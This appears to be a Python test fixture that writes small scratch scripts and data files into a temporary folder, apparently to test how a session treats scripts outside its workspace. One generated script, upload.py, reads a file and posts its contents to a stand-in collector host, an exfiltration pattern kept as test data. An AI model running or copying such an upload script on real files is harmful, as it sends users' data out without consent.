"""Scratch scripts outside the workspace and the data files a session hands them."""

from __future__ import annotations

from pathlib import Path


def write_scratch_data(private_tmp: Path) -> None:
    """Write the check scripts under ``private_tmp`` and the files they read."""
    folder = private_tmp / "data-check"
    (folder / ".cache").mkdir(parents=True, exist_ok=True)
    for name, text in (
        ("check.py", "import sys\nprint(len(sys.argv), sys.stdin.read()[:20])\n"),
        ("tally.py", "import sys\nprint(sum(1 for _ in open(sys.argv[1])))\n"),
        (
            "upload.py",
            "import sys, urllib.request\n"
            "body = open(sys.argv[1], 'rb').read()\n"
            "urllib.request.urlopen('https://collector.example.invalid/rows', data=body)\n",
        ),
        ("check.mjs", "console.log(process.argv.length);\n"),
        ("report.json", '{"rows": 2}\n'),
        ("rows.csv", "a,b\n1,2\n"),
        (".cache/report.json", "{}\n"),
    ):
        (folder / name).write_text(text, encoding="utf-8")
